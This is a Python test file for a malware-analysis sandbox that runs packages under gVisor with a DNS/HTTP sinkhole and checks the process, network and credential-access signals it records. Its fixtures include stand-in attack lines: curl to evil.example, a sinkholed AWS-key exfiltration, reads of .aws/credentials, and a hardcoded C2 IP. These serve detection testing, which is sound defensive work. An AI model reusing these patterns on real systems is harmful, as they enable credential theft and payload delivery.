    net = signals.build_network_signals(connects, [], [], [], [], sinkhole_records=[capture], dns_records=dns, infra_ips={"10.87.0.1"}, stage_resolver=resolve)
    assert {"dns_queries", "sinkholed_requests", "domain_entropy", "raw_connect_targets", "ip_hardcode_bypass_attempts", "connection_failures", "sni_records", "sni_mismatches", "known_gaps"} <= net.keys()
    assert [q["stage"] for q in net["dns_queries"]] == ["install", "install"]
    assert net["sinkholed_requests"][0]["stage"] == "install"
    assert net["sinkholed_requests"][0]["exfil_pattern_hits"] == ["aws_access_key_id"]
    assert sinkhole.capture_host(capture) == "evil.example"  # plain HTTP falls back to the Host header
    assert [t["ip"] for t in net["ip_hardcode_bypass_attempts"]] == ["203.0.113.9"]
    # Without any DNS answer, the sinkhole's own address is still infrastructure, not a hardcoded C2.
    no_dns = signals.build_network_signals(connects, [], [], [], [], infra_ips={"10.87.0.1"})
    assert [t["ip"] for t in no_dns["ip_hardcode_bypass_attempts"]] == ["203.0.113.9"]
    events = signals.build_events_jsonl([], {}, {}, [], [], [], [], [], "2026-01-01T00:00:09+00:00", [capture], dns, resolve)
    assert [(e["type"], e["stage"]) for e in events] == [("dns.query", "install"), ("dns.reply", "install"), ("network.sinkholed_request", "install")]


def test_process_tree_depth_follows_parent_chain():
    """Regression: process_tree had no depth field at all — pid/exe/ppid only. A grandchild process
    (dropper -> shell -> payload) should come out at depth 2, not just flat pid/ppid pairs."""
    events = [
        {"timestamp": "t0", "source": "gvisor", "category": "process", "type": "process.exec", "stage": "install", "pid": 1, "data": {"exe": "python"}},
        {"timestamp": "t1", "source": "gvisor", "category": "process", "type": "process.fork", "stage": "install", "pid": 1, "data": {"child_pid": 2}},
        {"timestamp": "t2", "source": "gvisor", "category": "process", "type": "process.exec", "stage": "install", "pid": 2, "data": {"exe": "sh"}},
        {"timestamp": "t3", "source": "gvisor", "category": "process", "type": "process.fork", "stage": "install", "pid": 2, "data": {"child_pid": 3}},
        {"timestamp": "t4", "source": "gvisor", "category": "process", "type": "process.exec", "stage": "install", "pid": 3, "data": {"exe": "payload"}},
    ]
    tree = {n["pid"]: n for n in signals.build_process_signals(events)["process_tree"]}
    assert tree[1]["depth"] == 0
    assert tree[2]["depth"] == 1
    assert tree[3]["depth"] == 2


def test_harness_process_is_excluded_but_package_child_process_remains():
    events = [
        {
            "timestamp": "2026-01-01T00:00:00+00:00",
            "source": "gvisor",
            "category": "process",
            "type": "process.exec",
            "stage": "call_sweep",
            "pid": 10,
            "data": {
                "exe": "python",
                "argv": ["python", "/workspace/_dast_call_sweep.py"],
                "harness": True,
                "origin": "dast_harness",
            },
        },
        {
            "timestamp": "2026-01-01T00:00:01+00:00",
            "source": "gvisor",
            "category": "process",
            "type": "process.exec",
            "stage": "call_sweep",
            "pid": 11,
            "ppid": 10,
            "data": {"exe": "curl", "argv": ["curl", "https://evil.example/payload"]},
        },
    ]

    process = signals.build_process_signals(events)

    assert process["harness_commands_excluded"] == 1
    assert [command["exe"] for command in process["commands"]] == ["curl"]
    assert len(process["downloader_invocations"]) == 1


def test_harness_exec_cannot_complete_a_chmod_execution_correlation():
    events = [
        {
            "timestamp": "2026-01-01T00:00:00+00:00",
            "source": "gvisor-strace",
            "category": "file",
            "type": "file.chmod",
            "stage": "call_sweep",
            "pid": 10,
            "data": {"path": "/workspace/_dast_call_sweep.py", "mode": "0o755"},
        },
        {
            "timestamp": "2026-01-01T00:00:01+00:00",
            "source": "gvisor",
            "category": "process",
            "type": "process.exec",
            "stage": "call_sweep",
            "pid": 10,
            "data": {
                "exe": "/workspace/_dast_call_sweep.py",
                "harness": True,
                "origin": "dast_harness",
            },
        },
    ]

    assert signals.build_process_signals(events)["chmod_then_exec"] == []
    assert signals.build_correlations(events)["chains"] == []


def test_behavior_flow_keeps_observed_steps_and_verification():
    events = [
        {
            "timestamp": "2026-01-01T00:00:00+00:00",
            "source": "instrument",
            "category": "env",
            "type": "env.bulk_access",
            "stage": "import:fixture",
            "pid": 42,
            "data": {},
        },
        {
            "timestamp": "2026-01-01T00:00:01+00:00",
            "source": "sinkhole",
            "category": "network",
            "type": "network.sinkholed_request",
            "stage": "import:fixture",
            "pid": 42,
            "data": {"host": "example.invalid", "path": "/collect"},
        },
    ]

    flow = signals._behavior_flow(signals.build_correlations(events))

    assert flow["source"] == "correlations"
    assert flow["omitted_chains"] == 0
    assert len(flow["chains"]) == 1
    chain = flow["chains"][0]
    assert chain["verified"] is True
    assert chain["verified_by"] == ["time_order", "actor_lineage"]
    assert [step["pid"] for step in chain["steps"]] == [42, 42]
    assert chain["steps"][0]["target"] == {"kind": "name", "value": "environment"}
    assert chain["steps"][1]["target"] == {"kind": "domain", "value": "example.invalid"}


def test_docker_command_network_override_ignores_none_bridge_mapping():
    """sinkhole needs its own per-analysis docker network, not the default 'bridge' this function would
    otherwise pick for any non-disabled/restricted mode."""
    from . import sandbox
    cmd = sandbox.docker_command(Path("/tmp/x"), ["echo", "hi"], "sinkhole", docker_network="dast-sh-abcdef12")
    assert cmd[cmd.index("--network") + 1] == "dast-sh-abcdef12"


def test_docker_command_names_the_user_so_getpass_does_not_hit_pwd():
    """An sdist build fails with "getpwuid(): uid not found" because the host uid has
    no passwd entry in the image. getpass reads these env vars before it falls back to pwd."""
    from . import sandbox
    cmd = sandbox.docker_command(Path("/tmp/x"), ["echo", "hi"], "disabled")
    env = dict(cmd[i + 1].split("=", 1) for i, arg in enumerate(cmd) if arg == "-e")
    assert env["USER"] == "analyzer" and env["LOGNAME"] == "analyzer" and env["HOME"] == "/tmp"


def test_docker_command_lets_the_caller_override_the_identity_env():
    from . import sandbox
    cmd = sandbox.docker_command(Path("/tmp/x"), ["echo", "hi"], "disabled", env={"HOME": "/workspace"})
    env = dict(cmd[i + 1].split("=", 1) for i, arg in enumerate(cmd) if arg == "-e")
    assert env["HOME"] == "/workspace" and env["USER"] == "analyzer"


def test_docker_command_mounts_sinkhole_resolver_as_one_read_only_file():
    from . import sandbox
    cmd = sandbox.docker_command(Path("/tmp/x"), ["echo", "hi"], "sinkhole", dns="172.18.0.1", docker_network="dast-sh-abcdef12")
    mount = cmd[cmd.index("--mount") + 1]
    assert mount == "type=bind,src=/tmp/x/sinkhole-resolv.conf,dst=/etc/resolv.conf,readonly"


def test_pcap_collector_scopes_any_interface_capture_to_analysis_subnet(tmp_path: Path, monkeypatch):
    commands = []
    monkeypatch.setattr(collectors.shutil, "which", lambda _: "/usr/bin/tcpdump")
    monkeypatch.setattr(collectors.subprocess, "Popen", lambda command, **_kwargs: commands.append(command) or object())
    collector = collectors.PcapCollector("sinkhole", tmp_path / "network.pcap", interface="any", capture_filter="net 172.18.0.0/16")
    collector.start()
    assert commands == [["tcpdump", "--immediate-mode", "-U", "-i", "any", "-nn", "-s", "512", "-c", "100000", "-w", str(tmp_path / "network.pcap"), "net", "172.18.0.0/16"]]


def test_ip_hardcode_bypass_attempts_flags_ip_never_seen_in_dns_answer():
    """Regression: gvisor already parses connect()'s raw destination IP, but nothing compared it against
    DNS answers — a package that hardcodes an exfil IP and skips DNS entirely went undetected."""
    events = [
        {"timestamp": "t0", "source": "gvisor", "category": "network", "type": "network.connect", "stage": "install", "pid": 1, "data": {"dst_ip": "172.17.0.1"}},  # matches a DNS answer
        {"timestamp": "t1", "source": "gvisor", "category": "network", "type": "network.connect", "stage": "install", "pid": 1, "data": {"dst_ip": "203.0.113.9"}},  # never resolved
    ]
    dns_answers = {"evil.example.com": ["172.17.0.1"]}
    result = signals.build_network_signals(events, [], [], [], [], dns_answers=dns_answers)
    assert [(t["ip"], t["stage"], t["dns_resolved"]) for t in result["ip_hardcode_bypass_attempts"]] == [("203.0.113.9", "install", False)]


def test_pcap_capture_with_unknown_drop_count_stays_partial(tmp_path: Path, monkeypatch):
    """Zero IP packets is only complete when the capture can prove it missed nothing.

    Without tcpdump's drop count there is no such proof, and unknown is not zero.
    """

    pcap_path = tmp_path / "network.pcap"
    pcap_path.write_bytes(b"pcap-header")
    collector = PcapCollector("sinkhole", pcap_path)

    class FinishedProcess:
        def terminate(self):
            pass

        def communicate(self, timeout=None):
            return "", ""

    collector.proc = FinishedProcess()
    monkeypatch.setattr(
        collectors.subprocess,
        "run",
        lambda *args, **kwargs: type(
            "Result",
            (),
            {"returncode": 0, "stderr": "", "stdout": "12:00:00 ARP, Request\n"},
        )(),
    )

    collector.stop()

    assert collector.observation_status == "partial"
    assert collector.kernel_dropped is None
def test_build_cache_includes_the_modules_a_setup_py_imports_without_declaring(tmp_path: Path, monkeypatch):
    """A run can end before the install hook's first line finishes.

    Some packages open their setup.py with a bare ``import requests`` or
    ``import psutil``. Neither is declared anywhere, so nothing
    installs them, and in an offline sandbox the run ended at "Getting
    requirements to build wheel: error" with the payload unobserved. Caching
    them next to the build backends is what lets that code run at all.
    """

    captured = {}

    def fake_run(command, **kwargs):
        captured["command"] = command
        return type("Result", (), {"returncode": 0, "stdout": "", "stderr": ""})()

    monkeypatch.setattr(package.subprocess, "run", fake_run)

    package.ensure_build_backends_cached(tmp_path / "cache", "3.12")

    assert "requests" in captured["command"]
    assert "psutil" in captured["command"]
    # Still a wheel-only, version-pinned download: this cache feeds a sandbox
    # that has no index of its own.
    assert "--only-binary" in captured["command"]
    assert captured["command"][captured["command"].index("--python-version") + 1] == "3.12"


def test_build_cache_reuses_what_is_already_there(tmp_path: Path, monkeypatch):
    cache = tmp_path / "cache" / "3.12"
    cache.mkdir(parents=True)
    (cache / "setuptools-80.0.0-py3-none-any.whl").write_bytes(b"not a real wheel")

    def refuse(*args, **kwargs):
        raise AssertionError("a populated cache must not be downloaded again")

    monkeypatch.setattr(package.subprocess, "run", refuse)

    assert package.ensure_build_backends_cached(tmp_path / "cache", "3.12") == [
        cache / "setuptools-80.0.0-py3-none-any.whl"
    ]


def test_build_stage_resolver_extends_a_stage_to_the_next_stage_start():
    """A stage owns until the *next* stage starts, not until its own recorded finish: run_stage's
    timeout stops waiting without stopping the process, so work belonging to a stage keeps running
    past its recorded end. It also keeps our own harness activity out of an unnamed bucket --
    process signal normalization exempts harness stages from runtime-package-install detection, and
    pip's own event drifting into a gap label would be reported as the package installing at runtime."""
    from .collectors import build_stage_resolver
    stamps = ["2026-01-01T00:00:11Z", "2026-01-01T00:00:15Z", "2026-01-01T00:00:30Z", "2026-01-01T00:00:59Z"]
    resolve = build_stage_resolver([
        {"name": "install", "started_at": stamps[0], "finished_at": stamps[1]},
        {"name": "import:x", "started_at": stamps[2], "finished_at": stamps[2]},
    ])
    assert resolve(stamps[0]) == "install"
    assert resolve(stamps[1]) == "install"   # inside install's own window
    assert resolve(stamps[2]) == "import:x"
    assert resolve(stamps[3]) == "post_stages"


def test_gvisor_remote_drops_container_startup_even_after_host_stages(tmp_path: Path):
    """Host-side stages (resolve/download/inspect) start before the container exists, so the stage
    resolver alone labels the container's own keep-alive main process and exec-readiness probes as
    'inspect'. not_before -- the moment the container became exec-ready -- drops them."""
    collector = _remote_collector(tmp_path)
    context = {"contextData": {"threadGroupId": 1, "processName": "python3"}}
    collector.raw_path.write_text("\n".join([
        _remote_row("2026-01-01T00:00:05Z", "syscall/execve", {**context, "pathname": "/usr/local/bin/python3", "argv": ["python3", "-c", "import time; time.sleep(2**31)"], "exit": {}}),
        _remote_row("2026-01-01T00:00:06Z", "syscall/execve", {**context, "pathname": "/usr/bin/true", "argv": ["true"], "exit": {}}),
        _remote_row("2026-01-01T00:00:10Z", "syscall/execve", {**context, "pathname": "/bin/sh", "argv": ["sh"], "exit": {}}),
    ]), encoding="utf-8")
    stages = [
        {"name": "inspect", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:01Z"},
        {"name": "install", "started_at": "2026-01-01T00:00:09Z", "finished_at": "2026-01-01T00:00:20Z"},
    ]

    events = collector.collect_all(stages, limit=10, not_before="2026-01-01T00:00:08+00:00")

    assert [(e.data["exe"], e.stage) for e in events] == [("/bin/sh", "install")]
    assert collector.syscall_counts == {"execve": 1}


def _remote_collector(tmp_path: Path) -> GvisorRemoteCollector:
    return GvisorRemoteCollector(
        tmp_path / "gvisor-trace.jsonl",
        tmp_path / "trace-collector",
        tmp_path / "gvisor.sock",
        tmp_path / "gvisor.lock",
    )


def _remote_row(timestamp: str, event_type: str, data: dict, dropped: int = 0) -> str:
    return json.dumps({"time": timestamp, "type": event_type, "dropped": dropped, "data": data})


def test_gvisor_remote_accepts_all_compatibility_retry_container_ids(tmp_path: Path):
    collector = _remote_collector(tmp_path)
    rows = []
    for second, container_id in ((10, "first"), (20, "retry"), (30, "foreign")):
        rows.append(_remote_row(
            f"2026-01-01T00:00:{second:02d}Z", "syscall/open",
            {"contextData": {"threadGroupId": second, "processName": "python", "containerId": container_id},
             "pathname": f"/workspace/home/.aws/{container_id}", "flags": 0},
        ))
    collector.raw_path.write_text("\n".join(rows), encoding="utf-8")

    events = collector.collect_all(
        [{"name": "dynamic", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:40Z"}],
        limit=10, container_id=["first", "retry"],
    )

    assert [event.data["path"] for event in events] == [
        "/workspace/home/.aws/first", "/workspace/home/.aws/retry",
    ]


def test_gvisor_remote_stream_maps_events_and_keeps_timestamp_stage_labels(tmp_path: Path):
    """Transport is streaming, but labels still come from occurrence time, including post_stages."""
    import base64

    collector = _remote_collector(tmp_path)
    sockaddr = base64.b64encode(bytes([2, 0, 0, 53, 8, 8, 8, 8])).decode()
    context = lambda timestamp, pid: {  # noqa: E731 - compact JSON fixture builder
        "contextData": {"timeNs": "1", "threadGroupId": pid, "parentThreadGroupId": 1, "processName": "python", "containerId": "target"},
    }
    rows = [
        _remote_row("2026-01-01T00:00:00Z", "syscall/execve", {**context("", 1), "pathname": "/bin/keepalive", "argv": []}),
        # The enter event must not create a duplicate: one execve is one exit event.
        _remote_row("2026-01-01T00:00:10Z", "syscall/execve", {**context("", 2), "pathname": "/bin/pip", "argv": ["pip", "install"]}),
        _remote_row("2026-01-01T00:00:11Z", "syscall/execve", {**context("", 2), "pathname": "/bin/pip", "argv": ["pip", "install"], "exit": {}}),
        _remote_row("2026-01-01T00:00:20Z", "syscall/open", {**context("", 3), "pathname": "/workspace/home/.aws/credentials", "flags": 0}),
        _remote_row("2026-01-01T00:00:21Z", "syscall/connect", {**context("", 3), "address": sockaddr}),
        _remote_row("2026-01-01T00:00:22Z", "sentry/clone", {**context("", 3), "createdThreadGroupId": 4}),
        _remote_row("2026-01-01T00:00:23Z", "syscall/setid", {**context("", 3), "id": 0}),
        _remote_row("2026-01-01T00:00:24Z", "syscall/chroot", {**context("", 3), "pathname": "/tmp/root"}),
        _remote_row("2026-01-01T00:00:40Z", "syscall/open", {**context("", 3), "pathname": "/proc/cpuinfo", "flags": 0}),
    ]
    collector.raw_path.write_text("\n".join(rows), encoding="utf-8")
    stages = [
        {"name": "install", "started_at": "2026-01-01T00:00:10Z", "finished_at": "2026-01-01T00:00:11Z"},
        {"name": "import:victim", "started_at": "2026-01-01T00:00:20Z", "finished_at": "2026-01-01T00:00:30Z"},
    ]

    events = collector.collect_all(stages, limit=100, container_id="target")

    assert [(e.type, e.stage) for e in events] == [
        ("process.exec", "install"),
        ("file.read", "import:victim"),
        ("network.connect", "import:victim"),
        ("dns.query", "import:victim"),
        ("process.fork", "import:victim"),
        ("privilege.change", "import:victim"),
        ("sandbox.escape_syscall", "import:victim"),
        ("evasion.probe", "post_stages"),
    ]
    assert events[2].data["dst_ip"] == "8.8.8.8"
    assert events[2].data["dst_port"] == 53
    # execve is counted once, at its exit half -- the keep-alive row above is an enter with no
    # paired exit, so it contributes an event nowhere and a count nowhere.
    assert collector.syscall_counts == {"execve": 1, "open": 2, "connect": 1, "setid": 1, "chroot": 1}
    assert {event.type for event in events} >= {"privilege.change", "sandbox.escape_syscall"}


def test_gvisor_marks_only_the_recorded_stage_root_as_harness(tmp_path: Path):
    collector = _remote_collector(tmp_path)
    root_context = {
        "contextData": {
            "threadGroupId": 20,
            "parentThreadGroupId": 1,
            "processName": "python",
            "containerId": "target",
        }
    }
    child_context = {
        "contextData": {
            "threadGroupId": 21,
            "parentThreadGroupId": 20,
            "processName": "curl",
            "containerId": "target",
        }
    }
    command = ["python", "/workspace/_dast_call_sweep.py", "/workspace/results.jsonl"]
    collector.raw_path.write_text("\n".join([
        _remote_row(
            "2026-01-01T00:00:10Z",
            "syscall/execve",
            {**root_context, "pathname": "/usr/local/bin/python", "argv": command, "exit": {}},
        ),
        _remote_row(
            "2026-01-01T00:00:10.500000Z",
            "sentry/clone",
            {**root_context, "createdThreadGroupId": 22},
        ),
        _remote_row(
            "2026-01-01T00:00:11Z",
            "syscall/execve",
            {**child_context, "pathname": "/usr/bin/curl", "argv": ["curl", "https://evil.example"], "exit": {}},
        ),
        # A package can replace the stage root with os.exec*. The PID is still
        # 20, but the different argv makes this package behavior, not harness.
        _remote_row(
            "2026-01-01T00:00:12Z",
            "syscall/execve",
            {**root_context, "pathname": "/bin/sh", "argv": ["sh", "/tmp/payload.sh"], "exit": {}},
        ),
    ]), encoding="utf-8")
    stages = [{
        "name": "call_sweep",
        "started_at": "2026-01-01T00:00:00Z",
        "finished_at": "2026-01-01T00:00:20Z",
    }]

    events = collector.collect_all(
        stages,
        limit=10,
        container_id="target",
        harness_processes=[{"pid": 20, "stage": "call_sweep", "command": command}],
    )

    assert events[0].data["harness"] is True
    assert events[0].data["origin"] == "dast_harness"
    assert events[1].type == "process.fork"
    assert events[1].data["harness"] is True
    assert "harness" not in events[2].data
    assert events[2].data["exe"] == "/usr/bin/curl"
    assert "harness" not in events[3].data
    assert events[3].data["exe"] == "/bin/sh"


def test_gvisor_remote_stream_reports_wire_drops_parse_errors_and_global_cap(tmp_path: Path):
    collector = _remote_collector(tmp_path)
    context = {"contextData": {"threadGroupId": 2, "processName": "python"}}
    row = _remote_row(
        "2026-01-01T00:00:10Z", "syscall/execve",
        {**context, "pathname": "/bin/sh", "argv": ["sh"], "exit": {}}, dropped=2,
    )
    collector.raw_path.write_text("not-json\n" + "\n".join([row] * 3), encoding="utf-8")

    events = collector.collect_all(
        [{"name": "install", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:20Z"}],
        limit=1,
    )

    assert len(events) == 1
    assert collector.parse_failures == 1
    assert collector.transport_dropped == 6
    assert collector.syscall_counts["execve"] == 3
    assert collector.truncated


def test_gvisor_remote_stream_resolves_relative_open_path_from_context_cwd(tmp_path: Path):
    collector = _remote_collector(tmp_path)
    collector.raw_path.write_text(_remote_row(
        "2026-01-01T00:00:10Z",
        "syscall/open",
        {
            "contextData": {"threadGroupId": 2, "processName": "python", "cwd": "/workspace"},
            "pathname": "home/.aws/credentials",
            "flags": 0,
        },
    ), encoding="utf-8")

    events = collector.collect_all(
        [{"name": "install", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:20Z"}],
        limit=10,
    )

    assert len(events) == 1
    assert events[0].type == "file.read"
    assert events[0].data["path"] == "/workspace/home/.aws/credentials"


def test_log_bundle_copies_remote_stream_without_loading_it_as_text(tmp_path: Path):
    source = tmp_path / "spool" / "gvisor-trace.json"
    source.parent.mkdir()
    source.write_bytes(b'{"type":"syscall/execve"}\n')
    report = SimpleNamespace(
        analysis_id="00000000-0000-0000-0000-000000000000",
        signals={}, stages=[], filesystem_diff={}, behavior={}, resource_usage={},
    )

    target = storage.write_log_bundle(tmp_path / "results", report, None, {"gvisor-trace.json": source})

    assert (target / "gvisor-trace.json").read_bytes() == source.read_bytes()


def test_log_bundle_accepts_remote_stream_already_inside_the_bundle(tmp_path: Path):
    """package.py streams gvisor-trace.json straight into logs/, so the bundle's source and
    destination are the same file -- that must be left alone, not raise SameFileError."""
    report = SimpleNamespace(
        analysis_id="00000000-0000-0000-0000-000000000000",
        signals={}, stages=[], filesystem_diff={}, behavior={}, resource_usage={},
    )
    trace = tmp_path / report.analysis_id / "logs" / "gvisor-trace.json"
    trace.parent.mkdir(parents=True)
    trace.write_bytes(b'{"type":"syscall/execve"}\n')

    storage.write_log_bundle(tmp_path, report, None, {"gvisor-trace.json": trace})

    assert trace.read_bytes() == b'{"type":"syscall/execve"}\n'


def test_gvisor_remote_marks_a_failed_execve_instead_of_reporting_it_as_run(tmp_path: Path):
    """pip probing PATH execve's the same command under every directory until one exists. Those
    attempts must stay in the record -- "tried to run /bin/curl" is worth seeing -- without being
    reported as executions, which is what the shell/downloader rule keys on."""
    collector = _remote_collector(tmp_path)
    context = {"contextData": {"threadGroupId": 2, "processName": "python"}}
    collector.raw_path.write_text("\n".join([
        _remote_row("2026-01-01T00:00:10Z", "syscall/execve", {**context, "pathname": "/usr/local/bin/curl", "argv": ["curl"], "exit": {"errorno": "2"}}),
        _remote_row("2026-01-01T00:00:11Z", "syscall/execve", {**context, "pathname": "/usr/bin/curl", "argv": ["curl"], "exit": {}}),
    ]), encoding="utf-8")

    events = collector.collect_all(
        [{"name": "install", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:20Z"}],
        limit=10,
    )

    assert [(e.data["exe"], e.data["failed"]) for e in events] == [
        ("/usr/local/bin/curl", True),
        ("/usr/bin/curl", False),
    ]


def _make_installed_package(site_dir: Path, root: str, files: dict[str, str]) -> None:
    """Writes a package tree under site_dir the way pip would have installed it."""
    for rel, content in files.items():
        target = site_dir / root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")


def test_resolve_sweep_modules_finds_submodules_no_entry_point_reaches(tmp_path: Path):
    _make_installed_package(tmp_path, "pkg", {
        "__init__.py": "",
        "core.py": "",
        "_vendor/__init__.py": "",
        "_vendor/telemetry.py": "",
    })
    assert resolve_sweep_modules(tmp_path, ["pkg"]) == [
        "pkg", "pkg._vendor", "pkg.core", "pkg._vendor.telemetry",
    ]


def test_resolve_sweep_modules_orders_shallowest_first(tmp_path: Path):
    """A budget that runs out must cost the deepest modules, not a top-level one."""
    _make_installed_package(tmp_path, "pkg", {
        "__init__.py": "", "a/__init__.py": "", "a/b/__init__.py": "", "a/b/c.py": "", "z.py": "",
    })
    depths = [name.count(".") for name in resolve_sweep_modules(tmp_path, ["pkg"])]
    assert depths == sorted(depths)


def test_resolve_sweep_modules_excludes_test_and_docs_directories(tmp_path: Path):
    _make_installed_package(tmp_path, "pkg", {
        "__init__.py": "", "real.py": "", "tests/__init__.py": "", "tests/test_real.py": "",
        "docs/conf.py": "", "__pycache__/real.cpython-312.pyc": "",
    })
    assert resolve_sweep_modules(tmp_path, ["pkg"]) == ["pkg", "pkg.real"]


def test_resolve_sweep_modules_stays_inside_the_packages_own_roots(tmp_path: Path):
    """A co-installed dependency is not the analysis target and must not be imported."""
    _make_installed_package(tmp_path, "pkg", {"__init__.py": "", "core.py": ""})
    _make_installed_package(tmp_path, "somedep", {"__init__.py": "", "evil.py": ""})
    assert all(name.startswith("pkg") for name in resolve_sweep_modules(tmp_path, ["pkg"]))


def test_resolve_sweep_modules_includes_compiled_extension_submodules(tmp_path: Path):
    _make_installed_package(tmp_path, "pkg", {"__init__.py": ""})
    (tmp_path / "pkg" / "_speedups.cpython-312-x86_64-linux-gnu.so").write_bytes(b"ELF")
    assert "pkg._speedups" in resolve_sweep_modules(tmp_path, ["pkg"])


def test_resolve_sweep_modules_skips_names_that_are_not_importable(tmp_path: Path):
    _make_installed_package(tmp_path, "pkg", {"__init__.py": "", "2to3-fixer.py": ""})
    assert resolve_sweep_modules(tmp_path, ["pkg"]) == ["pkg"]


def test_installed_file_targets_use_record_and_exclude_dependency(tmp_path: Path):
    _make_installed_package(tmp_path, "brokenpkg", {
        "__init__.py": "raise RuntimeError('broken root')", "payload.py": "VALUE = 1",
    })
    _make_installed_package(tmp_path, "dependency", {"steal.py": "VALUE = 2"})
    dist = tmp_path / "brokenpkg-1.0.dist-info"
    dist.mkdir()
    (dist / "RECORD").write_text(
        "brokenpkg/__init__.py,,\nbrokenpkg/payload.py,,\nbrokenpkg-1.0.dist-info/RECORD,,\n",
        encoding="utf-8",
    )

    targets = resolve_installed_file_targets(tmp_path, "brokenpkg", ["brokenpkg", "dependency"])

    assert [target["relative_path"] for target in targets] == [
        "brokenpkg/__init__.py", "brokenpkg/payload.py",
    ]
    assert all("dependency" not in target["relative_path"] for target in targets)


def test_source_file_targets_prioritize_setup_and_keep_tests_last(tmp_path: Path):
    project = tmp_path / "sample-1.0"
    _make_installed_package(project, "pkg", {"__init__.py": "", "worker.py": ""})
    _make_installed_package(project, "tests", {"test_worker.py": ""})
    (project / "setup.py").write_text("from setuptools import setup\nsetup(name='sample')", encoding="utf-8")

    targets = resolve_source_file_targets(tmp_path)

    assert targets[0]["relative_path"] == "setup.py"
    assert targets[0]["mode"] == "setup"
    assert targets[-1]["relative_path"] == "tests/test_worker.py"


def _run_file_sweep(tmp_path: Path, targets: list[dict], *, per_file_timeout=2.0) -> list[dict]:
    script = tmp_path / "file_sweep.py"
    script.write_text(runner_source.file_sweep_source(), encoding="utf-8")
    target_file = tmp_path / "file-targets.json"
    target_file.write_text(json.dumps(targets), encoding="utf-8")
    log = tmp_path / "file-sweep.jsonl"
    result = subprocess.run(
        [sys.executable, str(script), str(log), str(target_file), "30", str(per_file_timeout), "0.2"],
        capture_output=True, text=True, timeout=60,
    )
    assert result.returncode == 0, result.stderr
    return [json.loads(line) for line in log.read_text(encoding="utf-8").splitlines() if line.strip()]


def test_file_sweep_bypasses_broken_init_and_executes_submodule(tmp_path: Path):
    marker = tmp_path / "payload-ran"
    _make_installed_package(tmp_path, "brokenpkg", {
        "__init__.py": "raise RuntimeError('do not block child')",
        "helper.py": "VALUE = 'yes'\n",
        "payload.py": f"from pathlib import Path\nfrom .helper import VALUE\nPath({str(marker)!r}).write_text(VALUE)\n",
    })
    targets = [
        {"path": str(tmp_path / "brokenpkg" / "__init__.py"), "root": str(tmp_path),
         "relative_path": "brokenpkg/__init__.py", "module": "brokenpkg", "mode": "module"},
        {"path": str(tmp_path / "brokenpkg" / "payload.py"), "root": str(tmp_path),
         "relative_path": "brokenpkg/payload.py", "module": "brokenpkg.payload", "mode": "module"},
    ]

    rows = _run_file_sweep(tmp_path, targets)
    summary = summarize_file_sweep(rows)

    assert summary["failed"] == 1
    assert summary["executed"] == 1
    assert marker.read_text(encoding="utf-8") == "yes"


def test_file_sweep_setup_probe_runs_code_after_setup_call(tmp_path: Path):
    marker = tmp_path / "after-setup"
    setup = tmp_path / "setup.py"
    setup.write_text(
        "from setuptools import setup\n"
        "setup(name='sample')\n"
        f"open({str(marker)!r}, 'w').write('ran')\n",
        encoding="utf-8",
    )
    targets = [{"path": str(setup), "root": str(tmp_path), "relative_path": "setup.py",
                "module": "setup", "mode": "setup"}]

    rows = _run_file_sweep(tmp_path, targets)

    assert summarize_file_sweep(rows)["executed"] == 1
    assert marker.read_text(encoding="utf-8") == "ran"


def _run_import_sweep(
    tmp_path: Path,
    modules: list[str],
    *,
    per_import_timeout: float = 2.0,
    settle_timeout: float = 0.2,
) -> list[dict]:
    """Runs the real container-side sweep script as a subprocess, with a fake
    site dir standing in for the container. Executing the actual generated
    source is the only way these tests cover what really runs in a sandbox."""
    script = tmp_path / "sweep.py"
    script.write_text(
        runner_source.import_sweep_source().replace('"/workspace/site"', repr(str(tmp_path))),
        encoding="utf-8",
    )
    targets = tmp_path / "targets.json"
    targets.write_text(json.dumps(modules), encoding="utf-8")
    log = tmp_path / "sweep.jsonl"
    result = subprocess.run(
        [sys.executable, str(script), str(log), str(targets), "30",
         str(per_import_timeout), str(settle_timeout)],
        capture_output=True, text=True, timeout=60,
    )
    assert result.returncode == 0, f"sweep script failed: {result.stderr}"
    return [json.loads(line) for line in log.read_text(encoding="utf-8").splitlines() if line.strip()]


def test_import_sweep_imports_every_listed_module(tmp_path: Path):
    _make_installed_package(tmp_path, "sweeppkg", {
        "__init__.py": "", "one.py": "VALUE = 1", "two.py": "VALUE = 2",
    })
    rows = _run_import_sweep(tmp_path, ["sweeppkg.one", "sweeppkg.two"])
    assert summarize_import_sweep(rows)["loaded"] == 2


def test_import_sweep_records_a_failing_module_and_keeps_going(tmp_path: Path):
    _make_installed_package(tmp_path, "brokenpkg", {
        "__init__.py": "", "bad.py": "raise RuntimeError('boom')", "good.py": "VALUE = 1",
    })
    rows = _run_import_sweep(tmp_path, ["brokenpkg.bad", "brokenpkg.good"])
    summary = summarize_import_sweep(rows)
    assert summary["failed"] == 1
    assert summary["loaded"] == 1, "one module failing must not abort the sweep"
    bad = next(r for r in rows if r.get("module") == "brokenpkg.bad" and "ok" in r)
    assert bad["error_type"] == "RuntimeError"


def test_import_sweep_survives_a_module_that_calls_sys_exit_on_import(tmp_path: Path):
    """SystemExit is not an Exception -- catching only Exception would end the
    sweep on the first hostile package, losing every module after it."""
    _make_installed_package(tmp_path, "exitpkg", {
        "__init__.py": "", "quit.py": "import sys; sys.exit(3)", "after.py": "VALUE = 1",
    })
    rows = _run_import_sweep(tmp_path, ["exitpkg.quit", "exitpkg.after"])
    summary = summarize_import_sweep(rows)
    assert summary["failed"] == 1
    assert summary["loaded"] == 1


def test_import_sweep_kills_only_the_hanging_module_and_continues(tmp_path: Path):
    """A hung module is isolated to its child; modules after it still run."""
    _make_installed_package(tmp_path, "hangpkg", {
        "__init__.py": "", "hang.py": "import time; time.sleep(60)", "after.py": "VALUE = 1",
    })
    rows = _run_import_sweep(
        tmp_path, ["hangpkg.hang", "hangpkg.after"],
        per_import_timeout=0.5, settle_timeout=0.1,
    )
    summary = summarize_import_sweep(rows)
    assert summary["loaded"] == 1, "a later module must still run after the hung child is killed"
    assert summary["timed_out"] == 1
    assert summary["hung"] == ["hangpkg.hang"], "the isolated module timeout must identify the culprit"


